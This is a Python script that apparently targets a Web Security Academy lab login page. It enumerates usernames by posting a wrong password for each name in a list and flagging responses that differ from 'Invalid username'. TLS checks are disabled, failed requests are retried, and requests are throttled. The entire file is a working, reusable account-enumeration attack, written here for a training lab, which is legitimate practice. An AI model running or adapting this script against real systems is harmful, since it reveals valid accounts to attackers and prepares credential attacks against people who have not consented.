import urllib.request, ssl, re, http.cookiejar, urllib.parse, time, json, sys
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
url = 'https://0a6f0052049513ca81605cba006900e4.web-security-academy.net/'
lists = json.load(open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authtest_lists.json'))
users = lists['users']
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
results = []
for i, u in enumerate(users):
    data = urllib.parse.urlencode({'username': u, 'password': 'wrongpassword999'}).encode()
    try:
        r = op.open(url + 'login', data=data, timeout=30)
        body = r.read().decode()
    except Exception:
        time.sleep(2)
        try:
            r = op.open(url + 'login', data=data, timeout=30)
            body = r.read().decode()
        except Exception:
            results.append((u, 'REQ_FAIL'))
            continue
    # FLEXIBLE: cari pesan apapun yang mengandung Invalid/Incorrect
    m = re.search(r'(Invalid username|Incorrect password)', body)
    msg = m.group(1) if m else 'NONE'
    results.append((u, msg))
    if msg != 'Invalid username':
        print(f"!!! DIFF: {u} -> {msg}", flush=True)
    if (i+1) % 30 == 0:
        print(f"progress {i+1}/{len(users)}", flush=True)
    time.sleep(0.3)
json.dump(results, open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authenum_slow.json', 'w'))
print("ENUMERATION COMPLETE", flush=True)
diff = [(u, m) for u, m in results if m != 'Invalid username']
print("VALID/DIFF:", diff, flush=True)
